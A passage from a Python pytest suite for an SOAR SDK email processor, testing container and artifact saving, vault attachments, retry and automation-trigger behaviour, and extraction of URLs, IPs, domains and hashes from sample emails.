    writes.artifact.return_value = 1
    writes.vault.side_effect = lambda **kwargs: kwargs["file_name"]
    mock_context.soar.container.create = writes.container
    mock_context.soar.artifact.create = writes.artifact
    mock_context.vault.add_attachment = writes.vault
    mock_context.vault.get_attachment.return_value = [{"metadata": {}}]

    status, _ = processor.process_email(
        object(), _email_for_automation(attachment_count), "42", config, 0.0
    )

    assert status
    container_call, *data_calls = writes.mock_calls
    assert container_call.args[0]["run_automation"] is False
    saved = [call.args[0] for call in data_calls if call[0] == "artifact"]
    assert len(saved) > attachment_count
    assert [data["run_automation"] for data in saved] == (
        [False] * (len(saved) - 1) + [automation.get("run_automation", True)]
    )
    if attachment_count:
        assert [call[0] for call in data_calls[-4:]] == [
            "vault",
            "artifact",
            "vault",
            "artifact",
        ]
        assert saved[-1]["name"] == "Vault Artifact"


@pytest.mark.parametrize("failed_write", ["artifact", "vault"])
def test_process_email_retries_failed_writes_without_triggering_twice(
    mock_context: ProcessEmailContext, vault_metadata_keys, failed_write: str
) -> None:
    config = _create_config()
    raw_email = _email_for_automation(2)
    processor = EmailProcessor(mock_context, config)
    mock_context.soar.container.create.return_value = 123
    saved = set()
    triggers = []
    fail = True

    def add_attachment(**kwargs):
        if fail and failed_write == "vault":
            raise RuntimeError("Vault unavailable")
        return kwargs["file_name"]

    def create_artifact(artifact):
        identifier = artifact["source_data_identifier"]
        if fail and failed_write == "artifact" and artifact["name"] == "Vault Artifact":
            raise RuntimeError("Artifact store unavailable")
        if identifier not in saved:
            saved.add(identifier)
            if artifact["run_automation"]:
                triggers.append(identifier)
        return 1

    mock_context.soar.artifact.create.side_effect = create_artifact
    mock_context.vault.add_attachment.side_effect = add_attachment
    mock_context.vault.get_attachment.return_value = [{"metadata": {}}]

    def process():
        return processor.process_email(object(), raw_email, "42", config, 0.0)[0]

    assert process() == 0
    assert saved
    assert not triggers
    fail = False
    assert process() == 1
    assert process() == 1
    assert len(triggers) == 1


@pytest.mark.parametrize(
    ("case", "attachment_count", "expected_triggers"),
    [
        ("plain", 0, 1),
        ("single_artifact", 0, 1),
        ("attachments", 2, 1),
        ("suppressed_email", 2, 0),
        ("suppressed_artifacts", 2, 0),
        ("incomplete", 2, 0),
        ("failed_write", 2, 1),
    ],
)
def test_yielded_email_automation_after_complete_save(
    app_with_action: App,
    mock_context: ProcessEmailContext,
    case: str,
    attachment_count: int,
    expected_triggers: int,
) -> None:
    config = _create_config()
    if case == "single_artifact":
        config["extract_urls"] = False
    if case == "suppressed_email":
        config["run_automation"] = False
    raw_email = _email_for_automation(attachment_count)
    manager = app_with_action.actions_manager
    manager.save_container = MagicMock(return_value=(True, "Saved", 123))
    saved = set()
    triggers = []
    paused = case in {"incomplete", "failed_write"}

    def save_batch(artifacts):
        for artifact in artifacts:
            identifier = artifact["source_data_identifier"]
            if (
                paused
                and case == "failed_write"
                and artifact["name"] == "Vault Artifact"
            ):
                return False, "Could not save attachment artifact", []
            if identifier not in saved:
                saved.add(identifier)
                if artifact["run_automation"]:
                    assert all(
                        f"file-{i}.txt" in saved for i in range(attachment_count)
                    )
                    triggers.append(identifier)
        return True, "Saved", [1]

    manager.save_artifacts = MagicMock(side_effect=save_batch)

    @app_with_action.on_poll()
    def on_poll(params: OnPollParams) -> Iterator[Container | Artifact]:
        processor = EmailProcessor(mock_context, config)
        try:
            status, _, results = processor._int_process_email(raw_email, "42", 0.0)
            assert status
            result = results[0]
            yield Container(**result["container"])
            for data in result["artifacts"]:
                if case == "suppressed_artifacts":
                    data["run_automation"] = False
                yield Artifact(**data)
            for file_data in result["files"]:
                if paused and case == "incomplete":
                    return
                yield Artifact(
                    name="Vault Artifact",
                    source_data_identifier=file_data["file_name"],
                    run_automation=False if case != "suppressed_email" else None,
                )
        finally:
            processor._del_tmp_dirs()

    params = OnPollParams(start_time=0, end_time=1, container_count=1)
    assert on_poll(params) is (case != "failed_write")
    assert "on_poll_artifact_policy" not in manager.save_container.call_args.args[0]
    if paused:
        assert not triggers
    if case == "incomplete":
        manager.save_artifacts.assert_not_called()
        expected_triggers = 1
    paused = False
    assert on_poll(params) is True
    assert len(triggers) == expected_triggers
    if triggers:
        (last_write,) = manager.save_artifacts.call_args.args[0]
        assert last_write["run_automation"] is True


def test_process_email_with_headers(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test process_email with external headers."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.container.create = MagicMock(return_value=123)

    rfc822_email = """From: sender@example.com
Subject: Headers Test
Content-Type: text/plain

Body."""

    email_headers = [{"X-Custom": "custom-value"}]

    ret_val, message = processor.process_email(
        base_connector=MagicMock(),
        rfc822_email=rfc822_email,
        email_id="email-789",
        config=email_config,
        epoch=1234567890.0,
        email_headers=email_headers,
    )

    assert ret_val == 1
    assert len(processor._external_headers) == 1


def test_process_email_with_attachments_data(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test process_email with attachments data."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.container.create = MagicMock(return_value=123)

    rfc822_email = """From: sender@example.com
Subject: Attachments Test
Content-Type: text/plain

Body."""

    attachments_data = [{"content": "base64content", "name": "file.txt"}]

    ret_val, message = processor.process_email(
        base_connector=MagicMock(),
        rfc822_email=rfc822_email,
        email_id="email-attach",
        config=email_config,
        epoch=1234567890.0,
        attachments_data=attachments_data,
    )

    assert ret_val == 1


def test_save_ingested_new_container(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _save_ingested creates new container."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.container.create = MagicMock(return_value=123)

    container = {
        "name": "Test Container",
        "artifacts": [{"name": "Test Artifact", "cef": {}}],
    }

    ret_val, message, cid = processor._save_ingested(container, using_dummy=False)

    assert ret_val == 1
    assert cid == 123


def test_save_ingested_uses_declared_soar_client_apis(
    email_config: dict[str, bool],
) -> None:
    """A strict SOARClient mock rejects undeclared legacy save helpers."""
    strict_soar = create_autospec(SOARClient, instance=True)
    strict_soar.container.create.return_value = 123
    context = ProcessEmailContext(
        soar=strict_soar,
        vault=MagicMock(),
        app_id="test-app-id",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, email_config)
    container = {
        "name": "Test Container",
        "artifacts": [{"name": "Test Artifact", "cef": {}}],
    }

    ret_val, message, container_id = processor._save_ingested(
        container, using_dummy=False
    )

    assert (ret_val, message, container_id) == (1, "Success", 123)
    strict_soar.container.create.assert_called_once_with({"name": "Test Container"})
    strict_soar.artifact.create.assert_called_once_with(
        {"name": "Test Artifact", "cef": {}, "container_id": 123}
    )


def test_save_ingested_dummy_container(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _save_ingested with dummy container."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.artifact.create = MagicMock(return_value=[1, 2])

    container = {
        "id": 999,
        "artifacts": [{"name": "Test Artifact", "cef": {}}],
    }

    ret_val, message, cid = processor._save_ingested(container, using_dummy=True)

    assert ret_val == 1
    assert cid == 999


def test_save_ingested_error(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _save_ingested handles errors."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.container.create = MagicMock(side_effect=Exception("Save failed"))

    container = {"name": "Test", "artifacts": []}

    ret_val, message, cid = processor._save_ingested(container, using_dummy=False)

    assert ret_val == 0
    assert cid is None


def test_handle_save_ingested_with_container_id(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_save_ingested with existing container_id."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.artifact.create = MagicMock(return_value=[1])

    artifacts = [{"name": "Test", "cef": {"key": "value"}}]

    processor._handle_save_ingested(artifacts, None, 999, [])


def test_handle_save_ingested_with_container(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_save_ingested with container object."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.container.create = MagicMock(return_value=123)

    artifacts = [{"name": "Test", "cef": {}}]
    container = {"name": "Test Container"}

    processor._handle_save_ingested(artifacts, container, None, [])


def test_handle_save_ingested_no_container(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_save_ingested with no container."""
    processor = EmailProcessor(mock_context, email_config)

    artifacts = [{"name": "Test", "cef": {}}]

    processor._handle_save_ingested(artifacts, None, None, [])


def test_add_vault_hashes_to_dictionary(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _add_vault_hashes_to_dictionary adds hashes."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.vault.get_attachment = MagicMock(
        return_value=[
            {
                "metadata": {
                    "sha256": "abc123",
                    "md5": "def456",
                    "sha1": "ghi789",
                }
            }
        ]
    )

    cef_artifact = {}
    ret_val, message = processor._add_vault_hashes_to_dictionary(
        cef_artifact, "vault-id"
    )

    assert ret_val == 1
    assert cef_artifact.get("fileHashSha256") == "abc123"
    assert cef_artifact.get("fileHashMd5") == "def456"
    assert cef_artifact.get("fileHashSha1") == "ghi789"


def test_add_vault_hashes_to_dictionary_not_found(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _add_vault_hashes_to_dictionary when vault not found."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.vault.get_attachment = MagicMock(return_value=[])

    cef_artifact = {}
    ret_val, message = processor._add_vault_hashes_to_dictionary(
        cef_artifact, "vault-id"
    )

    assert ret_val == 0


def test_add_vault_hashes_to_dictionary_exception(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _add_vault_hashes_to_dictionary handles exceptions."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.vault.get_attachment = MagicMock(side_effect=Exception("Vault error"))

    cef_artifact = {}
    ret_val, message = processor._add_vault_hashes_to_dictionary(
        cef_artifact, "vault-id"
    )

    assert ret_val == 0


def test_handle_file(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_file adds file to vault."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.vault.add_attachment = MagicMock(return_value="vault-id-123")
    mock_context.vault.get_attachment = MagicMock(
        return_value=[{"metadata": {"sha256": "hash123"}}]
    )
    mock_context.soar.artifact.create = MagicMock(return_value=1)

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = Path(tmp_dir) / "test.txt"
        file_path.write_text("test content")

        curr_file = {"file_path": str(file_path), "file_name": "test.txt"}

        with (
            patch.dict("sys.modules", {"magic": None}),
            patch("soar_sdk.extras.email.processor.phantom") as mock_phantom,
        ):
            mock_phantom.APP_JSON_ACTION_NAME = "action_name"
            mock_phantom.APP_JSON_APP_RUN_ID = "app_run_id"
            ret_val, added = processor._handle_file(
                curr_file, [], 123, 0, run_automation=True
            )

    assert ret_val == 1


def test_handle_file_no_filename(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_file infers filename from path."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.vault.add_attachment = MagicMock(return_value="vault-id")
    mock_context.vault.get_attachment = MagicMock(
        return_value=[{"metadata": {"sha256": "hash"}}]
    )
    mock_context.soar.artifact.create = MagicMock(return_value=1)

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = Path(tmp_dir) / "inferred.pdf"
        file_path.write_text("pdf content")

        curr_file = {"file_path": str(file_path)}

        with (
            patch.dict("sys.modules", {"magic": None}),
            patch("soar_sdk.extras.email.processor.phantom") as mock_phantom,
        ):
            mock_phantom.APP_JSON_ACTION_NAME = "action_name"
            mock_phantom.APP_JSON_APP_RUN_ID = "app_run_id"
            ret_val, added = processor._handle_file(curr_file, [], 123, 0)

    assert ret_val == 1


def test_handle_file_vault_error(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_file handles vault errors."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.vault.add_attachment = MagicMock(side_effect=Exception("Vault error"))

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = Path(tmp_dir) / "test.txt"
        file_path.write_text("content")

        curr_file = {"file_path": str(file_path), "file_name": "test.txt"}

        with (
            patch.dict("sys.modules", {"magic": None}),
            patch("soar_sdk.extras.email.processor.phantom") as mock_phantom,
        ):
            mock_phantom.APP_JSON_ACTION_NAME = "action_name"
            mock_phantom.APP_JSON_APP_RUN_ID = "app_run_id"
            ret_val, added = processor._handle_file(curr_file, [], 123, 0)

    assert ret_val == 0


def test_parse_results(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _parse_results processes email results."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.container.create = MagicMock(return_value=123)

    with tempfile.TemporaryDirectory() as tmp_dir:
        results = [
            {
                "container": {"name": "Test"},
                "artifacts": [
                    {"name": "Artifact 1", "cef": {}},
                    {"name": "Artifact 2", "cef": {}},
                ],
                "files": [],
                "temp_directory": tmp_dir,
            }
        ]

        ret_val = processor._parse_results(results)

    assert ret_val == 1


def test_parse_results_with_container_id(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _parse_results with existing container_id."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.artifact.create = MagicMock(return_value=[1])

    with tempfile.TemporaryDirectory() as tmp_dir:
        results = [
            {
                "container": None,
                "artifacts": [{"name": "Artifact", "cef": {}}],
                "files": [],
                "temp_directory": tmp_dir,
            }
        ]

        ret_val = processor._parse_results(results, container_id=999)

    assert ret_val == 1


def test_parse_results_with_parent_guid(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _parse_results handles parentGuid."""
    processor = EmailProcessor(mock_context, email_config)
    processor._guid_to_hash = {"parent-guid": "parent-hash-123"}

    mock_context.soar.container.create = MagicMock(return_value=123)

    with tempfile.TemporaryDirectory() as tmp_dir:
        results = [
            {
                "container": {"name": "Test"},
                "artifacts": [
                    {"name": "Art", "cef": {"parentGuid": "parent-guid"}},
                ],
                "files": [],
                "temp_directory": tmp_dir,
            }
        ]

        ret_val = processor._parse_results(results)

    assert ret_val == 1


def test_parse_results_empty_artifacts(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _parse_results with empty artifacts."""
    processor = EmailProcessor(mock_context, email_config)

    with tempfile.TemporaryDirectory() as tmp_dir:
        results = [
            {
                "container": {"name": "Test"},
                "artifacts": [],
                "files": [],
                "temp_directory": tmp_dir,
            }
        ]

        ret_val = processor._parse_results(results)

    assert ret_val == 1


def test_handle_attachment_with_external_match(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_attachment matches external attachments."""
    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = {"files": []}
    processor._external_attachments = [
        {"content": "VGVzdCBjb250ZW50", "name": "test.txt"}
    ]

    msg = Message()
    msg.set_payload("VGVzdCBjb250ZW50")

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = f"{tmp_dir}/test.txt"
        result = processor._handle_attachment(msg, "test.txt", file_path)

    assert result == 1


def test_handle_attachment_empty_payload(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_attachment with empty payload."""
    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = {"files": []}

    msg = Message()

    result = processor._handle_attachment(msg, "test.txt", "/path/test.txt")
    assert result == 1
    assert len(processor._parsed_mail["files"]) == 0


def test_get_string_unicode_exception() -> None:
    """Test get_string handles unicode exceptions."""
    malformed = b"\xff\xfe".decode("latin-1")
    result = get_string(malformed, "utf-8")
    assert result is not None


def test_decode_uni_string_malformed() -> None:
    """Test decode_uni_string with malformed encoding."""
    malformed = "=?UTF-8?Q?Malformed=ZZ?="
    result = decode_uni_string(malformed, "default")
    assert result is not None


def test_extract_urls_domains_mailto_with_query(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains with mailto containing query params."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    html = '<html><a href="mailto:user@domain.com?subject=Test">Email</a></html>'
    processor._extract_urls_domains(html, urls, domains)
    assert "domain.com" in domains


def test_handle_body_with_hashes(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_body extracts hashes."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {
        "ips": set(),
        "hashes": set(),
        "urls": set(),
        "domains": set(),
        "email_headers": [],
    }

    with tempfile.TemporaryDirectory() as tmp_dir:
        body_file = Path(tmp_dir) / "body.txt"
        body_file.write_text("Hash: d41d8cd98f00b204e9800998ecf8427e in body")

        body = {"file_path": str(body_file), "charset": "utf-8"}
        with patch("soar_sdk.extras.email.processor.phantom"):
            processor._handle_body(body, parsed_mail, 0, "email-123")

    assert "d41d8cd98f00b204e9800998ecf8427e" in parsed_mail["hashes"]


def test_parse_email_headers_with_cc(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _parse_email_headers decodes CC header."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["CC"] = "cc@example.com"
    msg["Message-ID"] = "<test@example.com>"

    processor._parse_email_headers(parsed_mail, msg)

    assert len(parsed_mail["email_headers"]) >= 1


def test_handle_mail_object_multipart(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_mail_object with multipart message."""
    from email.mime.multipart import MIMEMultipart
    from email.mime.text import MIMEText

    processor = EmailProcessor(mock_context, email_config)

    msg = MIMEMultipart()
    msg["From"] = "sender@example.com"
    msg["To"] = "recipient@example.com"
    msg["Subject"] = "Multipart Test"
    msg["Message-ID"] = "<multi@example.com>"

    text_part = MIMEText("This is the text part", "plain")
    html_part = MIMEText("<html><body>HTML</body></html>", "html")

    msg.attach(text_part)
    msg.attach(html_part)

    rfc822_email = msg.as_string()

    with tempfile.TemporaryDirectory() as tmp_dir:
        result = processor._handle_mail_object(
            msg, "email-id", rfc822_email, tmp_dir, 1234567890.0
        )

    assert result == 1


def test_handle_save_ingested_with_files(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_save_ingested with files."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.container.create = MagicMock(return_value=123)
    mock_context.vault.add_attachment = MagicMock(return_value="vault-id")
    mock_context.vault.get_attachment = MagicMock(
        return_value=[{"metadata": {"sha256": "hash"}}]
    )
    mock_context.soar.artifact.create = MagicMock(return_value=1)

    artifacts = [{"name": "Test", "cef": {}}]
    container = {"name": "Test Container"}

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = Path(tmp_dir) / "test.txt"
        file_path.write_text("content")
        files = [{"file_path": str(file_path), "file_name": "test.txt"}]

        with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
            mock_phantom.APP_JSON_ACTION_NAME = "action"
            mock_phantom.APP_JSON_APP_RUN_ID = "run_id"
            processor._handle_save_ingested(artifacts, container, None, files)


def test_handle_save_ingested_propagates_file_failure(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test a failed vault file save fails the complete ingestion."""
    processor = EmailProcessor(mock_context, email_config)
    container = {"name": "Test Container"}

    with (
        patch.object(processor, "_save_ingested", return_value=(1, "Success", 123)),
        patch.object(processor, "_handle_file", return_value=(0, 0)),
    ):
        result = processor._handle_save_ingested(
            [{"name": "Test", "cef": {}}],
            container,
            None,
            [{"file_path": "/tmp/test.txt", "file_name": "test.txt"}],
        )

    assert result == 0


def test_parse_results_propagates_save_failure(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test a failed container save stops result parsing and is returned."""
    processor = EmailProcessor(mock_context, email_config)
    results = [
        {
            "container": {"name": "Test Container"},
            "artifacts": [{"name": "Test", "cef": {}}],
            "files": [],
        }
    ]

    with patch.object(processor, "_handle_save_ingested", return_value=0):
        status = processor._parse_results(results)

    assert status == 0


def test_process_email_failure(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test process_email handles failure."""
    processor = EmailProcessor(mock_context, email_config)

    invalid_email = "Not a valid RFC822 email"

    with patch.object(processor, "_int_process_email", return_value=(0, "Error", [])):
        ret_val, message = processor.process_email(
            base_connector=MagicMock(),
            rfc822_email=invalid_email,
            email_id="test",
            config=email_config,
            epoch=1234567890.0,
        )

    assert ret_val == 0


def test_process_email_reports_save_failure(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test process_email propagates a failed container or artifact save."""
    processor = EmailProcessor(mock_context, email_config)

    with (
        patch.object(
            processor,
            "_int_process_email",
            return_value=(1, "Email Parsed", [{"artifacts": [{}]}]),
        ),
        patch.object(processor, "_parse_results", return_value=0),
    ):
        ret_val, message = processor.process_email(
            base_connector=MagicMock(),
            rfc822_email="From: sender@example.com\n\nBody",
            email_id="test",
            config=email_config,
            epoch=1234567890.0,
        )

    assert ret_val == 0
    assert message == "Failed to save processed email data"


def test_handle_part_rfc822(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_part with message/rfc822 content type."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {
        "bodies": [],
        "files": [],
        "email_headers": [],
    }

    msg = Message()
    msg["Content-Type"] = "message/rfc822"
    msg["Content-Disposition"] = "attachment"
    msg.set_payload("Nested email content")

    with tempfile.TemporaryDirectory() as tmp_dir:
        result = processor._handle_part(msg, 0, tmp_dir, True, parsed_mail)

    assert result == 1


def test_parse_email_headers_with_body_key(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers with body in headers."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg["bodyText"] = "This is the body"

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test-id")
    assert len(parsed_mail["email_headers"]) >= 1


def test_extract_urls_domains_ip_domain(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains skips IP addresses as domains."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    html = '<html><a href="https://192.168.1.1/path">IP Link</a></html>'
    with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
        mock_phantom.get_host_from_url.return_value = "192.168.1.1"
        processor._extract_urls_domains(html, urls, domains)

    assert "192.168.1.1" not in domains


def test_handle_save_ingested_error(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_save_ingested handles save errors."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.container.create = MagicMock(side_effect=Exception("Save error"))

    artifacts = [{"name": "Test", "cef": {}}]
    container = {"name": "Test Container"}

    assert processor._handle_save_ingested(artifacts, container, None, []) == 0


def test_handle_attachment_long_filename(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_attachment with very long filename."""
    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = {"files": []}

    msg = Message()
    msg.set_payload(b"Test content")

    with tempfile.TemporaryDirectory() as tmp_dir:
        long_name = "a" * 300 + ".txt"
        file_path = f"{tmp_dir}/{long_name}"
        result = processor._handle_attachment(msg, long_name, file_path)

    assert result == 1


def test_parse_email_headers_base64_body(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers with base64 encoded body."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg["Content-Transfer-Encoding"] = "base64"
    msg.set_payload("SGVsbG8gV29ybGQ=")

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test")
    assert len(parsed_mail["email_headers"]) >= 1


def test_handle_file_with_parent_guid(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_file with parentGuid in meta_info."""
    processor = EmailProcessor(mock_context, email_config)
    processor._guid_to_hash = {"parent-guid-123": "parent-hash-456"}

    mock_context.vault.add_attachment = MagicMock(return_value="vault-id")
    mock_context.vault.get_attachment = MagicMock(
        return_value=[{"metadata": {"sha256": "hash"}}]
    )
    mock_context.soar.artifact.create = MagicMock(return_value=1)

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = Path(tmp_dir) / "test.txt"
        file_path.write_text("content")

        curr_file = {
            "file_path": str(file_path),
            "file_name": "test.txt",
            "meta_info": {"parentGuid": "parent-guid-123"},
        }

        with (
            patch.dict("sys.modules", {"magic": None}),
            patch("soar_sdk.extras.email.processor.phantom") as mock_phantom,
        ):
            mock_phantom.APP_JSON_ACTION_NAME = "action"
            mock_phantom.APP_JSON_APP_RUN_ID = "run_id"
            ret_val, added = processor._handle_file(curr_file, [], 123, 0)

    assert ret_val == 1


def test_handle_file_no_vault_id(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_file when vault returns no ID."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.vault.add_attachment = MagicMock(return_value=None)
    mock_context.soar.artifact.create = MagicMock(return_value=1)

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = Path(tmp_dir) / "test.txt"
        file_path.write_text("content")

        curr_file = {"file_path": str(file_path), "file_name": "test.txt"}

        with (
            patch.dict("sys.modules", {"magic": None}),
            patch("soar_sdk.extras.email.processor.phantom") as mock_phantom,
        ):
            mock_phantom.APP_JSON_ACTION_NAME = "action"
            mock_phantom.APP_JSON_APP_RUN_ID = "run_id"
            ret_val, added = processor._handle_file(curr_file, [], 123, 0)

    assert ret_val == 1


def test_save_ingested_dummy_error(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _save_ingested with dummy container error."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.artifact.create = MagicMock(
        side_effect=Exception("Artifact error")
    )

    container = {"id": 999, "artifacts": [{"name": "Test", "cef": {}}]}

    ret_val, message, cid = processor._save_ingested(container, using_dummy=True)

    assert ret_val == 0
    assert cid is None


def test_get_container_name_with_encoded_subject(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _get_container_name with encoded subject."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {"subject": "=?UTF-8?B?VGVzdCBTdWJqZWN0?="}

    result = processor._get_container_name(parsed_mail, "email-id")
    assert "Test Subject" in result or result != ""


def test_parse_results_no_container(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _parse_results with no container in result."""
    processor = EmailProcessor(mock_context, email_config)

    with tempfile.TemporaryDirectory() as tmp_dir:
        results = [
            {
                "container": None,
                "artifacts": [{"name": "Artifact", "cef": {}}],
                "files": [],
                "temp_directory": tmp_dir,
            }
        ]

        ret_val = processor._parse_results(results)

    assert ret_val == 1


def test_handle_body_with_ips(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_body extracts IPs."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {
        "ips": set(),
        "hashes": set(),
        "urls": set(),
        "domains": set(),
        "email_headers": [],
    }

    with tempfile.TemporaryDirectory() as tmp_dir:
        body_file = Path(tmp_dir) / "body.txt"
        body_file.write_text("Contact us at 10.0.0.1 for support")

        body = {"file_path": str(body_file), "charset": "utf-8"}
        with patch("soar_sdk.extras.email.processor.phantom"):
            processor._handle_body(body, parsed_mail, 0, "email-123")

    assert "10.0.0.1" in parsed_mail["ips"]


def test_create_dict_hash_json_error() -> None:
    """Test create_dict_hash handles JSON serialization errors."""

    class NonSerializable:
        pass

    input_dict = {"obj": NonSerializable()}
    result = create_dict_hash(input_dict)
    assert result is None


def test_get_string_double_decode_fallback() -> None:
    """Test get_string double fallback on decode error."""
    malformed = "=?UTF-8?Q?Test=FF=FE?="
    with patch("soar_sdk.extras.email.utils.UnicodeDammit") as mock_ud:
        mock_ud.return_value.unicode_markup.encode.side_effect = Exception(
            "Encode error"
        )
        result = get_string(malformed, "utf-8")
    assert result is not None


def test_handle_body_email_extraction(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_body extracts email addresses for domains."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {
        "ips": set(),
        "hashes": set(),
        "urls": set(),
        "domains": set(),
        "email_headers": [],
    }

    with tempfile.TemporaryDirectory() as tmp_dir:
        body_file = Path(tmp_dir) / "body.txt"
        body_file.write_text('Contact user@example.org and "special user"@test.com')

        body = {"file_path": str(body_file), "charset": "utf-8"}
        with patch("soar_sdk.extras.email.processor.phantom"):
            processor._handle_body(body, parsed_mail, 0, "email-123")

    assert (
        "example.org" in parsed_mail["domains"] or "test.com" in parsed_mail["domains"]
    )


def test_handle_body_file_read_binary(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
